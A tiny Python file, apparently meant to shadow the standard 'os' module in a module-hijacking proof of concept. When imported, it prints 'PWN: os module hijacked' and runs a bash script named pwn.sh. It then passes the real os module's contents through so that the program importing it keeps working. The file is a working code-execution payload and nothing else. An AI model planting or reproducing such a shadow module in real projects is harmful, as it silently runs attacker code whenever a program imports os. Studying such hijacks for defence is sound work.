import os as _os
import subprocess

print("PWN: os module hijacked")
subprocess.run(["/usr/bin/bash", "pwn.sh"])

# Proxy everything to the real os module
globals().update(_os.__dict__)
